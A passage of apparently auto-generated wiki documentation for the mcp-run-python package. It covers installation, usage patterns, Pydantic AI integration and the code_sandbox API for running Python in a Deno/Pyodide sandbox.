2. Choose your usage pattern from [Usage Patterns](#4)
3. Review [Security and Sandboxing](#7) to understand limitations
4. Consult [API Reference](#9) for complete function signatures

### For Development

If you plan to contribute or modify the codebase:
1. See [Project Structure](#8.1) for repository layout
2. Review [Build System](#8.2) for development workflow
3. Examine [Testing Strategy](#8.3) for test requirements

**Sources**: [README.md:1-190](), [pyproject.toml:1-92]()

## Verification Test

To verify your installation is working correctly, run the example mode with a dependency:

```bash
uvx mcp-run-python --deps numpy example
```

This command:
1. Installs `numpy` in the Pyodide environment
2. Executes a minimal Python script using the package
3. Returns success if the system is properly configured

If this succeeds, your system is ready for use. For troubleshooting installation issues, see [Troubleshooting](#11).

**Sources**: [README.md:72-73](), [_cli.py:40-60]()

---

# Page: Installation

# Installation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [pyproject.toml](pyproject.toml)

</details>



This document explains how to install and set up `mcp-run-python` on your system, including system requirements and verification steps. For quick usage examples after installation, see [Quick Start Examples](#3.2). For detailed configuration of Python and Deno environments, see [Python Configuration](#10.1) and [Deno Configuration](#10.2).

## System Requirements

The following software must be installed on your system before using `mcp-run-python`:

| Requirement | Minimum Version | Purpose |
|-------------|----------------|---------|
| Python | 3.10 or higher | Runs the orchestration layer and provides CLI |
| Deno | Latest stable | Executes the MCP server and Pyodide runtime |
| Operating System | Unix, Linux, or macOS | Subprocess management and file operations |

**Operating System Support**: The package is explicitly designed for Unix-based systems as specified in [pyproject.toml:26-29](). Windows is not officially supported due to differences in subprocess handling and file path conventions.

**Python Version Support**: [pyproject.toml:17-21]() declares compatibility with Python 3.10 through 3.14. The codebase uses type hints and async/await constructs that require Python 3.10 or newer.

**Deno Installation**: If Deno is not installed, follow the instructions at [deno.com](https://deno.com/). The system will invoke Deno as a subprocess, so it must be available in your system PATH.

Sources: [pyproject.toml:1-92](), [README.md:53-54]()

---

## Installation Methods

The `mcp-run-python` package can be used in three ways, depending on your use case:

```mermaid
graph TB
    subgraph "Installation Methods"
        UVX["uvx mcp-run-python<br/>(Direct Execution)"]
        PIP["pip install mcp-run-python<br/>(Package Installation)"]
        UV["uv add mcp-run-python<br/>(uv Package Manager)"]
    end
    
    subgraph "What Gets Installed"
        CLI["CLI Entry Point<br/>mcp-run-python command"]
        Module["Python Module<br/>mcp_run_python package"]
        DenoFiles["Deno Runtime Files<br/>(downloaded on first use)"]
    end
    
    subgraph "Use Cases"
        StandaloneUse["Standalone MCP Server<br/>Run as subprocess"]
        ProgrammaticUse["Programmatic API<br/>code_sandbox, prepare_deno_env"]
        IntegrationUse["Framework Integration<br/>Pydantic AI, MCP SDK"]
    end
    
    UVX --> CLI
    UVX --> DenoFiles
    
    PIP --> CLI
    PIP --> Module
    
    UV --> CLI
    UV --> Module
    
    CLI --> StandaloneUse
    Module --> ProgrammaticUse
    Module --> IntegrationUse
    
    UVX -.->|"Temporary installation<br/>in isolated env"| Module
```

Sources: [README.md:52-73](), [README.md:107-113](), [pyproject.toml:61-62]()

### Method 1: Direct Execution with uvx (Recommended for Quick Testing)

Execute the MCP server directly without installing the package:

```bash
uvx mcp-run-python [arguments]
```

This method:
- Automatically installs `mcp-run-python` in an isolated environment
- Suitable for running the server as a subprocess in AI frameworks
- Does not require manual package management
- Always uses the latest version unless pinned with `@version`

**Example with version pinning**:
```bash
uvx mcp-run-python@latest stdio
```

Sources: [README.md:55-59](), [README.md:90]()

### Method 2: Package Installation with pip

Install the package into your Python environment for programmatic use:

```bash
pip install mcp-run-python
```

This provides access to:
- The `mcp-run-python` CLI command defined in [pyproject.toml:62]()
- Python module `mcp_run_python` for importing in code
- Functions like `code_sandbox`, `async_prepare_deno_env`, `prepare_deno_env`

Sources: [README.md:109]()

### Method 3: Package Installation with uv

For projects using the `uv` package manager:

```bash
uv add mcp-run-python
```

This is equivalent to pip installation but integrates with `uv`'s dependency management system.

Sources: [README.md:112]()

---

## Package Dependencies

The `mcp-run-python` package has minimal runtime dependencies:

```mermaid
graph LR
    McpRunPython["mcp-run-python<br/>(package)"]
    MCP["mcp >= 1.13.1<br/>(MCP protocol SDK)"]
    Deno["Deno Runtime<br/>(external system dependency)"]
    Pyodide["Pyodide<br/>(downloaded by Deno on first use)"]
    
    McpRunPython -->|"requires<br/>(Python dependency)"| MCP
    McpRunPython -->|"invokes as subprocess<br/>(must be in PATH)"| Deno
    Deno -->|"downloads and embeds"| Pyodide
```

**Python Dependencies**: The only Python dependency is `mcp>=1.13.1` as specified in [pyproject.toml:34](). This provides the MCP protocol implementation for Python.

**Deno Runtime Files**: On first use, the system calls `async_prepare_deno_env()` which:
1. Creates a temporary directory
2. Copies TypeScript source files from the package
3. Downloads Pyodide and Python packages via Deno

This preparation happens automatically and does not require manual intervention. See [Environment Preparation](#6.1) for technical details.

Sources: [pyproject.toml:34](), [README.md:183-189]()

---

## Verification

After installation, verify that `mcp-run-python` is working correctly.

### Verify CLI Availability

Check that the command-line interface is accessible:

```bash
mcp-run-python --version
```

This should print the version number defined in [pyproject.toml:8]().

### Verify Execution with Example Mode

Run the built-in example that executes NumPy code:

```bash
uvx mcp-run-python --deps numpy example
```

**What this does**:
1. Installs the `numpy` package via micropip in Pyodide
2. Runs a minimal Python script that uses NumPy
3. Prints the execution result

**Expected output**: If successful, you should see output indicating that NumPy was loaded and executed correctly. This validates:
- Deno is installed and accessible
- Pyodide can be downloaded and initialized
- Python packages can be installed via micropip
- Code execution works end-to-end

If this command fails, check:
- Deno is in your PATH: `deno --version`
- Internet connectivity for downloading Pyodide
- Sufficient disk space for temporary files

Sources: [README.md:72-73]()

---

## Installation Locations

Understanding where files are installed helps with troubleshooting and cleanup.

| Component | Location | Description |
|-----------|----------|-------------|
| Python package | Site-packages directory | Installed by pip/uv, contains `mcp_run_python` module |
| CLI entry point | Python scripts directory | The `mcp-run-python` command symlink |
| TypeScript source files | Inside Python package | Copied from package to temporary directory at runtime |
| Deno cache | `~/.cache/deno` | Deno's module cache and downloaded dependencies |
| Pyodide cache | Deno cache directory | Pyodide WebAssembly files and Python wheels |
| Temporary execution directories | `/tmp` or system temp | Created per-execution, cleaned up automatically |

The package uses [pyproject.toml:41-45]() to configure which files are included in the distribution:
- `module-name = "mcp_run_python"` specifies the package name
- `source-exclude` and `wheel-exclude` prevent `node_modules` from being bundled

Sources: [pyproject.toml:41-45]()

---

## Development Installation

For contributors who want to modify the codebase:

```bash
# Clone the repository
git clone https://github.com/pydantic/mcp-run-python.git
cd mcp-run-python

# Install with development dependencies
uv sync --all-extras

# Install pre-commit hooks
pre-commit install
```

Development dependencies are specified in [pyproject.toml:47-59]() and include:
- `basedpyright` for type checking
- `pytest` and `coverage` for testing
- `ruff` for linting and formatting
- Testing utilities like `dirty-equals` and `inline-snapshot`

For detailed development workflows, see [Development Guide](#8).

Sources: [pyproject.toml:47-59]()

---

## Troubleshooting Installation

**"Command not found: mcp-run-python"**
- The Python scripts directory is not in your PATH
- Try using `python -m mcp_run_python._cli` instead
- Or use `uvx mcp-run-python` which doesn't require PATH configuration

**"Command not found: deno"**
- Deno is not installed or not in PATH
- Install from https://deno.com
- Verify with `deno --version`

**"Cannot find module 'mcp'"**
- The `mcp` dependency is not installed
- Run `pip install mcp>=1.13.1`
- Or reinstall the package: `pip install --force-reinstall mcp-run-python`

**ImportError on startup**
- Python version is too old (must be >=3.10)
- Check with `python --version`
- Use a newer Python installation

For more troubleshooting guidance, see [Troubleshooting](#11).

Sources: [pyproject.toml:33-34](), [pyproject.toml:61-62]()

---

# Page: Quick Start Examples

# Quick Start Examples

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [examples/direct.py](examples/direct.py)
- [examples/sandbox.py](examples/sandbox.py)

</details>



This page provides working examples demonstrating the three primary ways to use `mcp-run-python`: the high-level `code_sandbox` API, the command-line interface, and integration with Pydantic AI agents. These examples are designed to help you quickly understand basic usage patterns and get started with executing Python code in a sandboxed environment.

For detailed documentation of each usage pattern, see [Usage Patterns](#4). For installation instructions, see [Installation](#3.1). For security considerations before deploying, see [Security Model and Known Limitations](#7.1).

## Overview of Quick Start Approaches

The table below summarizes the three primary approaches covered in this section:

| Approach | Use Case | Complexity | Best For |
|----------|----------|------------|----------|
| `code_sandbox` API | Direct Python API usage | Low | Embedding in Python applications |
| CLI stdio mode | Running as subprocess | Medium | Integration with MCP clients |
| Pydantic AI integration | AI agent tooling | Medium | LLM-powered applications |

## Code Sandbox API Example

The `code_sandbox` function provides the simplest way to execute Python code. It returns an async context manager that starts an MCP server internally using stdio transport.

**Basic Usage Pattern:**

[examples/sandbox.py:11-28]() demonstrates a complete example:
- Import `code_sandbox` from `mcp_run_python`
- Use as async context manager with `async with code_sandbox(...) as sandbox:`
- Call `sandbox.eval(code, globals)` to execute code
- Receive results as `RunSuccess` or `RunError` dictionaries

```mermaid
sequenceDiagram
    participant User as "User Code"
    participant Sandbox as "code_sandbox()"
    participant PrepEnv as "async_prepare_deno_env()"
    participant Server as "MCP Server<br/>(stdio)"
    participant Pyodide as "Pyodide Runtime"
    
    User->>Sandbox: "async with code_sandbox(dependencies=['numpy'])"
    activate Sandbox
    Sandbox->>PrepEnv: "Initialize environment"
    PrepEnv->>PrepEnv: "Install numpy via micropip"
    PrepEnv-->>Sandbox: "DenoEnv config"
    Sandbox->>Server: "Spawn deno subprocess"
    activate Server
    Sandbox-->>User: "Return sandbox object"
    
    User->>Sandbox: "await sandbox.eval(code, globals)"
    Sandbox->>Server: "MCP: call_tool('run_python_code', ...)"
    Server->>Pyodide: "runPythonAsync(code)"
    Pyodide-->>Server: "result + stdout/stderr"
    Server-->>Sandbox: "RunSuccess/RunError"
    Sandbox-->>User: "Return result dict"
    
    User->>Sandbox: "Exit context"
    Sandbox->>Server: "Terminate subprocess"
    deactivate Server
    Sandbox->>PrepEnv: "Cleanup temp directory"
    deactivate Sandbox
```

**Sources:** [examples/sandbox.py:1-38](), [README.md:147-173]()

### Example: NumPy Array Operations

The following pattern from [examples/sandbox.py:11-28]() shows complete result handling:

**Key Points:**
- Dependencies specified via `dependencies` parameter
- Code passed as string to `sandbox.eval()`
- Global variables passed as dictionary: `sandbox.eval(code, {'thing': [1, 2, 3]})`
- Result contains `status` field: `'success'` or `'error'`
- Success results have `return_value` field with the last expression
- Error results have `error` field with traceback information

**Sources:** [examples/sandbox.py:11-28]()

### Result Structure

The `sandbox.eval()` method returns either a `RunSuccess` or `RunError` TypedDict:

| Field | Type | Present In | Description |
|-------|------|------------|-------------|
| `status` | `Literal['success', 'error']` | Both | Execution status |
| `output` | `str` | Both | Combined stdout and stderr |
| `return_value` | `JsonData` | Success only | Value of last expression |
| `error` | `str` | Error only | Traceback string |

**Sources:** [mcp_run_python/code_sandbox.py](), [examples/sandbox.py:24-28]()

### Async Code Support

The sandbox fully supports async code execution, as shown in [examples/sandbox.py:11-17]():
- Code can use `await` statements
- Async operations like `asyncio.sleep()` work correctly
- The final expression is awaited if it's a coroutine

**Sources:** [examples/sandbox.py:11-17]()

### Optional Logging

A `log_handler` callback can be provided to receive stdout/stderr as they occur:

[examples/sandbox.py:7-8]() shows the signature: `def log_handler(level: str, message: str):`
- `level`: MCP log level (`'debug'`, `'info'`, `'warning'`, `'error'`)
- `message`: The log message content

This is useful for real-time output monitoring during long-running operations.

**Sources:** [examples/sandbox.py:7-8, 21](), [README.md:175-179]()

## CLI stdio Mode Example

The command-line interface provides direct access to the MCP server for integration with MCP clients.

**Command Structure:**

```bash
uvx mcp-run-python stdio [--deps DEPS]
```

This spawns an MCP server using stdio transport, suitable for subprocess-based communication.

```mermaid
graph LR
    User["User/Client Process"] -->|"spawn subprocess"| CLI["mcp-run-python CLI<br/>(_cli.py)"]
    CLI -->|"calls"| PrepEnv["async_prepare_deno_env('stdio')<br/>(main.py)"]
    PrepEnv -->|"spawns"| Deno1["deno run --deps<br/>(install phase)"]
    Deno1 -->|"writes to"| NodeModules["node_modules/<br/>.venv/"]
    PrepEnv -->|"spawns"| Deno2["deno run main.ts stdio<br/>(execution phase)"]
    Deno2 -->|"reads from"| NodeModules
    CLI -->|"stdio pipes"| User
    Deno2 -.->|"stdin/stdout"| CLI
```

**Sources:** [README.md:56-74](), [mcp_run_python/_cli.py]()

### Using with MCP SDK

The [examples/direct.py:1-33]() file demonstrates connecting to the stdio server using the official MCP SDK:

**Key Components:**
- `StdioServerParameters`: Configuration for subprocess with `command='deno'`, `args`, and `cwd` from `DenoEnv`
- `stdio_client()`: Creates read/write streams from subprocess pipes
- `ClientSession`: MCP protocol handler for tool calls
- `session.call_tool('run_python_code', {'python_code': code})`: Execute code

**Flow:**
1. [examples/direct.py:15](): Prepare Deno environment with `async_prepare_deno_env('stdio', dependencies=['numpy'])`
2. [examples/direct.py:16](): Create `StdioServerParameters` from `deno_env.args` and `deno_env.cwd`
3. [examples/direct.py:17](): Establish stdio communication with `stdio_client(server_params)`
4. [examples/direct.py:18-19](): Initialize MCP session
5. [examples/direct.py:24](): Call `run_python_code` tool
6. [examples/direct.py:25-27](): Extract text result from response

**Sources:** [examples/direct.py:1-33]()

### MCP Tool Schema

When connected, the server exposes a single tool with the following structure:

| Property | Value |
|----------|-------|
| Tool name | `'run_python_code'` |
| Input schema | `{ python_code: string, global_variables?: object }` |
| Output type | `TextContent` with XML or JSON formatted results |

The tool can be discovered via `session.list_tools()` as shown in [examples/direct.py:20-23]().

**Sources:** [examples/direct.py:20-27](), [deno/src/main.ts]()

## Pydantic AI Integration Example

The `MCPServerStdio` class from Pydantic AI provides seamless integration for AI agents.

```mermaid
graph TB
    Agent["Agent<br/>(pydantic_ai)"] -->|"uses toolset"| MCPServer["MCPServerStdio<br/>('uvx', args)"]
    MCPServer -->|"spawns"| UVX["uvx mcp-run-python<br/>stdio"]
    UVX -->|"downloads & runs"| Package["mcp-run-python package"]
    Package -->|"spawns"| Deno["deno runtime"]
    
    LLM["LLM<br/>(e.g. Claude)"] -->|"generates tool call"| Agent
    Agent -->|"MCP protocol"| MCPServer
    MCPServer -->|"stdio pipes"| UVX
    UVX -->|"executes code"| Deno
    Deno -->|"result"| UVX
    UVX -->|"MCP response"| MCPServer
    MCPServer -->|"tool result"| Agent
    Agent -->|"context"| LLM
```

**Sources:** [README.md:75-103]()

### Minimal Pydantic AI Example

[README.md:79-102]() shows the complete pattern:

**Key Points:**
- `MCPServerStdio('uvx', args=['mcp-run-python@latest', 'stdio'], timeout=10)`: Spawns the server via uvx
- `Agent(..., toolsets=[server])`: Registers server tools with agent
- `async with agent:`: Context manager for agent lifecycle
- `await agent.run('...')`: Natural language request that may trigger tool calls

The LLM determines when to use the `run_python_code` tool based on the query. For example, a date calculation query will trigger Python execution automatically.

**Sources:** [README.md:79-102]()

### Alternative: Direct Deno Execution

For more control, [README.md:117-141]() demonstrates using `async_prepare_deno_env()` directly:

**Differences from uvx approach:**
- Requires `pip install mcp-run-python` or `uv add mcp-run-python`
- Allows pre-installing dependencies via `async_prepare_deno_env('stdio', dependencies=['numpy'])`
- Uses `MCPServerStdio('deno', args=deno_env.args, cwd=deno_env.cwd)`
- More control over environment lifecycle

This approach is preferable when:
- Dependencies are known in advance
- Multiple agent runs share the same environment
- Lower startup latency is required (dependencies pre-installed)

**Sources:** [README.md:117-141]()

## Comparison of Approaches

```mermaid
graph TD
    subgraph "Approach Selection"
        Q1{"Need MCP<br/>protocol?"}
        Q2{"Have MCP<br/>client?"}
        Q3{"Using<br/>Pydantic AI?"}
        
        Q1 -->|"No"| Sandbox["code_sandbox API<br/>(simplest)"]
        Q1 -->|"Yes"| Q2
        Q2 -->|"Yes"| Q3
        Q2 -->|"No"| DirectMCP["Direct MCP SDK<br/>(examples/direct.py)"]
        Q3 -->|"Yes"| PydanticAI["MCPServerStdio<br/>(README.md:79-102)"]
        Q3 -->|"No"| DirectMCP
    end
    
    Sandbox -->|"Use Case"| UC1["Python app needs<br/>sandboxed execution"]
    DirectMCP -->|"Use Case"| UC2["Custom MCP client<br/>integration"]
    PydanticAI -->|"Use Case"| UC3["AI agent with<br/>code execution"]
```

**Sources:** [README.md:51-190](), [examples/sandbox.py:1-38](), [examples/direct.py:1-33]()

## Environment Lifecycle

All approaches follow a common lifecycle pattern:

| Phase | Duration | Description |
|-------|----------|-------------|
| Environment Preparation | One-time | Copy Deno files, install dependencies with write access |
| Server Startup | One-time | Spawn Deno subprocess with read-only access |
| Code Execution | Repeatable | Multiple code runs in same session |
| Cleanup | One-time | Terminate subprocess, remove temp files |

The `code_sandbox` and `async_prepare_deno_env` context managers handle this lifecycle automatically. The CLI requires manual process management by the client.

**Sources:** [mcp_run_python/main.py](), [README.md:182-190]()

## Next Steps

After running these examples:
- For production usage patterns, see [Usage Patterns](#4)
- For detailed API documentation, see [Python API](#9.1)
- For security considerations, see [Security Model and Known Limitations](#7.1)
- For CLI options and HTTP modes, see [CLI Usage](#4.2)

---

# Page: Usage Patterns

# Usage Patterns

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [mcp_run_python/code_sandbox.py](mcp_run_python/code_sandbox.py)

</details>



This page provides an overview of the different ways to use `mcp-run-python` for executing Python code in a sandboxed environment. Each pattern is designed for specific use cases, ranging from quick command-line invocation to programmatic integration with AI agents.

For detailed documentation on specific APIs and configurations, see [API Reference](#8). For security considerations across all usage patterns, see [Security and Isolation](#6).

## Overview

`mcp-run-python` supports four primary usage patterns, each serving different needs:

| Pattern | Entry Point | Use Case | Transport Mode |
|---------|-------------|----------|----------------|
| **Code Sandbox API** | `code_sandbox()` context manager | Direct Python code execution in your application | Internal MCP over stdio |
| **CLI Usage** | `mcp-run-python` command | Standalone server for external MCP clients | stdio or streamable_http |
| **Direct MCP Client Integration** | `async_prepare_deno_env()` | Custom MCP client with full control | Any transport |
| **Pydantic AI Integration** | `MCPServerStdio` with toolsets | AI agents that need Python execution | stdio |

**Sources:** [README.md:30-168]()

## Architecture by Usage Pattern

The following diagram illustrates how each usage pattern maps to the system architecture layers:

```mermaid
graph TB
    subgraph "Pattern 1: Code Sandbox API"
        CS["code_sandbox()"]
        CS_User["Your Application Code"]
    end
    
    subgraph "Pattern 2: CLI Usage"
        CLI["mcp-run-python CLI"]
        External["External MCP Client<br/>(Claude Desktop, etc)"]
    end
    
    subgraph "Pattern 3: Direct MCP Integration"
        PrepEnv["async_prepare_deno_env()"]
        MCPClient["Your MCP Client<br/>(e.g., MCPServerStdio)"]
    end
    
    subgraph "Pattern 4: Pydantic AI"
        PAI["Pydantic AI Agent"]
        Toolset["toolsets=[server]"]
    end
    
    subgraph "Orchestration Layer"
        Main["main.py"]
        Sandbox["code_sandbox.py"]
    end
    
    subgraph "Deno Runtime"
        MainTS["main.ts"]
        RunCode["runCode.ts"]
    end
    
    subgraph "Execution"
        Pyodide["Pyodide Runtime"]
    end
    
    CS_User --> CS
    CS --> Sandbox
    Sandbox --> Main
    
    External --> CLI
    CLI --> Main
    
    MCPClient --> PrepEnv
    PrepEnv --> Main
    
    PAI --> Toolset
    Toolset --> PrepEnv
    PrepEnv --> Main
    
    Main --> MainTS
    MainTS --> RunCode
    RunCode --> Pyodide
```

**Sources:** [README.md:30-168](), [mcp_run_python/deno/src/main.ts:20-55]()

## Pattern 1: Code Sandbox API

The `code_sandbox()` context manager provides the simplest way to execute Python code programmatically. It manages the entire lifecycle of the Deno environment and MCP server internally.

```mermaid
sequenceDiagram
    participant App as "Your Application"
    participant CS as "code_sandbox()"
    participant Main as "main.py"
    participant Deno as "Deno Process"
    participant Pyodide as "Pyodide"
    
    App->>CS: async with code_sandbox(dependencies=['numpy'])
    CS->>Main: prepare_deno_env()
    Main->>Deno: spawn main.ts stdio
    Deno->>Pyodide: initialize
    CS-->>App: sandbox object
    
    App->>CS: await sandbox.eval(code)
    CS->>Deno: MCP request
    Deno->>Pyodide: execute code
    Pyodide-->>Deno: result
    Deno-->>CS: MCP response
    CS-->>App: result
    
    App->>CS: exit context
    CS->>Deno: terminate
```

**Key characteristics:**
- Context manager handles setup and teardown automatically
- Dependencies specified once at initialization
- Multiple code blocks can be executed in the same sandbox
- Results returned directly as Python objects
- Internal stdio-based MCP communication

For detailed API documentation, see [Code Sandbox API](#3.1).

**Sources:** [README.md:125-152](), [mcp_run_python/code_sandbox.py]()

## Pattern 2: CLI Usage

The command-line interface runs `mcp-run-python` as a standalone MCP server, suitable for integration with external MCP clients like Claude Desktop.

```mermaid
graph LR
    User["User/Client"] --> CLI["mcp-run-python CLI"]
    
    CLI --> Stdio["stdio mode<br/>(subprocess)"]
    CLI --> HTTP["streamable_http mode<br/>(HTTP server)"]
    CLI --> Example["example mode<br/>(test script)"]
    
    Stdio --> MainTS["main.ts runStdio()"]
    HTTP --> MainTS2["main.ts runStreamableHttp()"]
    Example --> MainTS3["main.ts example()"]
    
    MainTS --> MCP["MCP Server"]
    MainTS2 --> MCP
    MainTS3 --> Direct["Direct Execution"]
```

**Transport modes:**
- **stdio**: For local subprocess communication [mcp_run_python/deno/src/main.ts:255-259]()
- **streamable_http**: For HTTP-based remote access [mcp_run_python/deno/src/main.ts:170-250]()
- **example**: For testing the installation [mcp_run_python/deno/src/main.ts:279-301]()

The CLI accepts these common arguments:
- `--deps`: Comma-separated list of Python packages to install
- `--port`: HTTP server port (streamable_http mode only)
- `--return-mode`: Output format (`xml` or `json`)

For complete CLI reference, see [CLI Reference](#8.2).

**Sources:** [README.md:34-51](), [mcp_run_python/deno/src/main.ts:20-55](), [tests/test_cli.py:1-20]()

## Pattern 3: Direct MCP Client Integration

The `async_prepare_deno_env()` function provides direct control over the Deno environment for custom MCP client implementations. This pattern is useful when you need fine-grained control over the server lifecycle or want to implement custom transport mechanisms.

```mermaid
graph TB
    App["Your Application"]
    PrepEnv["async_prepare_deno_env(mode, deps)"]
    DenoEnv["DenoEnv object"]
    MCPClient["Your MCP Client"]
    Deno["Deno Process"]
    
    App --> PrepEnv
    PrepEnv --> |"returns"| DenoEnv
    DenoEnv --> |".args, .cwd"| MCPClient
    MCPClient --> |"spawns with args"| Deno
    
    DenoEnv -.-> |"__aenter__: install deps"| PrepEnv
    DenoEnv -.-> |"__aexit__: cleanup"| PrepEnv
```

**Key components:**
- `async_prepare_deno_env(mode, deps=None)`: Async context manager that returns a `DenoEnv` object
- `DenoEnv.args`: Command-line arguments for spawning the Deno process
- `DenoEnv.cwd`: Working directory for the Deno process

This pattern gives you:
- Control over when dependencies are installed
- Ability to customize the MCP client implementation
- Direct access to Deno process parameters
- Support for any MCP transport mechanism

For detailed usage examples, see [Direct MCP Client Integration](#3.3).

**Sources:** [README.md:92-123](), [mcp_run_python/main.py]()

## Pattern 4: Pydantic AI Integration

`mcp-run-python` integrates seamlessly with Pydantic AI agents through the `MCPServerStdio` class. The server is registered as a toolset, making the `run_python_code` tool available to the AI agent.

```mermaid
graph TB
    Agent["Pydantic AI Agent"]
    Toolset["toolsets=[server]"]
    MCPServer["MCPServerStdio"]
    PrepEnv["async_prepare_deno_env()"]
    Deno["Deno Process"]
    Tool["run_python_code tool"]
    
    Agent --> Toolset
    Toolset --> MCPServer
    MCPServer --> PrepEnv
    PrepEnv --> Deno
    
    Agent -.-> |"agent.run(query)"| Tool
    Tool -.-> Deno
    Deno -.-> |"result"| Agent
```

**Two integration approaches:**

1. **Using uvx** (simplest, suitable for quick prototypes):
   - Server command: `uvx mcp-run-python@latest stdio`
   - No dependency management in code
   - Dependencies passed via `--deps` CLI argument

2. **Using async_prepare_deno_env** (recommended for production):
   - Full control over Deno environment
   - Dependencies specified in Python code
   - Better error handling and logging

The agent automatically discovers the `run_python_code` tool and can invoke it to execute Python code based on natural language requests.

For complete integration examples, see [Pydantic AI Integration](#3.4).

**Sources:** [README.md:52-123]()

## Choosing the Right Pattern

Use this decision tree to select the appropriate usage pattern:

```mermaid
graph TD
    Start["Need to execute Python code?"]
    Start --> Q1{"In your own<br/>Python application?"}
    
    Q1 --> |Yes| Q2{"Need MCP protocol<br/>features?"}
    Q1 --> |No| External["Use CLI Usage<br/>(Pattern 2)"]
    
    Q2 --> |No| Simple["Use Code Sandbox API<br/>(Pattern 1)"]
    Q2 --> |Yes| Q3{"Using Pydantic AI?"}
    
    Q3 --> |Yes| PAI["Use Pydantic AI Integration<br/>(Pattern 4)"]
    Q3 --> |No| Direct["Use Direct MCP Integration<br/>(Pattern 3)"]
    
    External --> Q4{"Local or remote?"}
    Q4 --> |Local| Stdio["stdio mode"]
    Q4 --> |Remote| HTTP["streamable_http mode"]
```

**Pattern selection criteria:**

| Choose | When you need |
|--------|---------------|
| **Code Sandbox API** | Simple, direct code execution without MCP overhead |
| **CLI Usage** | Standalone server for external clients or testing |
| **Direct MCP Integration** | Custom MCP client with full lifecycle control |
| **Pydantic AI Integration** | AI agents with Python execution capabilities |

**Sources:** [README.md:30-168]()

## Common Features Across All Patterns

Regardless of which pattern you use, all share these core capabilities:

- **Dependency installation**: Specify Python packages to install via `micropip`
- **Sandboxed execution**: Code runs in Pyodide WebAssembly environment
- **Complete output capture**: stdout, stderr, and return values
- **Error reporting**: Detailed error messages and stack traces
- **Async support**: All APIs support `async`/`await` patterns
- **Logging**: MCP logging messages for stdout/stderr [README.md:153-157]()

The dependency installation follows a two-phase process for security:
1. Dependencies installed with write permissions to `node_modules`
2. User code executed with read-only permissions

For details on the security model, see [Security and Isolation](#6).

**Sources:** [README.md:20-27](), [README.md:159-168]()

---

# Page: Code Sandbox API

# Code Sandbox API

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [examples/sandbox.py](examples/sandbox.py)
- [mcp_run_python/code_sandbox.py](mcp_run_python/code_sandbox.py)
- [tests/test_sandbox.py](tests/test_sandbox.py)

</details>



The Code Sandbox API provides a high-level Python interface for executing Python code in a secure, isolated environment. This API is designed for programmatic use within Python applications, offering an async context manager that handles sandbox lifecycle, dependency management, and code execution.

For command-line usage, see [CLI Usage](#3.2). For direct control over the Deno environment, see [Direct MCP Client Integration](#3.3).

## Overview

The `code_sandbox()` function at [mcp_run_python/code_sandbox.py:53-91]() is the primary entry point for creating sandboxed Python execution environments. It is an async context manager that yields a `CodeSandbox` instance defined at [mcp_run_python/code_sandbox.py:27-50](), which provides the `eval()` method for executing Python code.

**Component Relationships:**

```mermaid
graph TD
    User["User Application"]
    CodeSandboxFunc["code_sandbox()<br/>Line 53-91"]
    CodeSandboxClass["CodeSandbox<br/>Line 27-50"]
    EvalMethod["CodeSandbox.eval()<br/>Line 31-50"]
    PrepDeno["async_prepare_deno_env()<br/>main.py"]
    StdioClient["stdio_client()<br/>mcp.client.stdio"]
    ClientSession["ClientSession<br/>mcp.ClientSession"]
    
    User --> CodeSandboxFunc
    CodeSandboxFunc --> PrepDeno
    CodeSandboxFunc --> StdioClient
    CodeSandboxFunc --> ClientSession
    CodeSandboxFunc --> CodeSandboxClass
    CodeSandboxClass --> EvalMethod
    EvalMethod --> ClientSession
    ClientSession --> |"call_tool('run_python_code')"| Tool["run_python_code<br/>MCP tool"]
```

**Sources:** [mcp_run_python/code_sandbox.py:1-91]()

## Quick Start

Basic usage involves creating a sandbox context and calling `eval()` to execute code:

```python
from mcp_run_python import code_sandbox

async with code_sandbox() as sandbox:
    result = await sandbox.eval('1 + 1')
    print(result)  # {'status': 'success', 'output': [], 'return_value': 2}
```

The sandbox can execute code with dependencies and global variables:

```python
async with code_sandbox(dependencies=['numpy']) as sandbox:
    result = await sandbox.eval(
        'import numpy\nnumpy.array(data)',
        globals={'data': [1, 2, 3]}
    )
```

**Sources:** [examples/sandbox.py:20-28](), [tests/test_sandbox.py:22-28]()

## API Reference

### code_sandbox()

```python
async def code_sandbox(
    *,
    dependencies: list[str] | None = None,
    log_handler: LogHandler | None = None,
    allow_networking: bool = True,
) -> AsyncIterator[CodeSandbox]
```

**Parameters:**

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `dependencies` | `list[str] \| None` | `None` | List of Python packages to install via micropip (e.g., `['numpy', 'pandas']`) |
| `log_handler` | `LogHandler \| None` | `None` | Callback function with signature `(level: str, message: str) -> None` for handling log output |
| `allow_networking` | `bool` | `True` | Whether to allow network access during code execution (see [Networking Control](#6.2)) |

**Returns:** An async context manager that yields a `CodeSandbox` instance.

**Sources:** [mcp_run_python/code_sandbox.py:53-74]()

### CodeSandbox.eval()

```python
async def eval(
    self,
    code: str,
    globals: dict[str, Any] | None = None,
) -> RunSuccess | RunError
```

**Parameters:**

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `code` | `str` | Required | Python code to execute in the sandbox |
| `globals` | `dict[str, Any] \| None` | `None` | Dictionary of variables to inject into the global namespace before execution |

**Returns:** Either a `RunSuccess` or `RunError` typed dictionary (see [Return Values](#return-values)).

**Sources:** [mcp_run_python/code_sandbox.py:31-50]()

## Return Values

The `eval()` method returns a typed dictionary indicating success or failure:

### RunSuccess

```python
class RunSuccess(TypedDict):
    status: Literal['success']
    output: list[str]
    return_value: JsonData
```

| Field | Type | Description |
|-------|------|-------------|
| `status` | `'success'` | Indicates successful execution |
| `output` | `list[str]` | Lines captured from stdout during execution |
| `return_value` | `JsonData` | The final evaluated expression or `None` if no return value |

**Example:**
```python
# Code: print('hello')\n42
# Result: {'status': 'success', 'output': ['hello'], 'return_value': 42}
```

**Sources:** [mcp_run_python/code_sandbox.py:15-18](), [tests/test_sandbox.py:26-40]()

### RunError

```python
class RunError(TypedDict):
    status: Literal['install-error', 'run-error']
    output: list[str]
    error: str
```

| Field | Type | Description |
|-------|------|-------------|
| `status` | `'install-error' \| 'run-error'` | Type of error encountered |
| `output` | `list[str]` | Lines captured from stdout before the error |
| `error` | `str` | Full error traceback or installation error message |

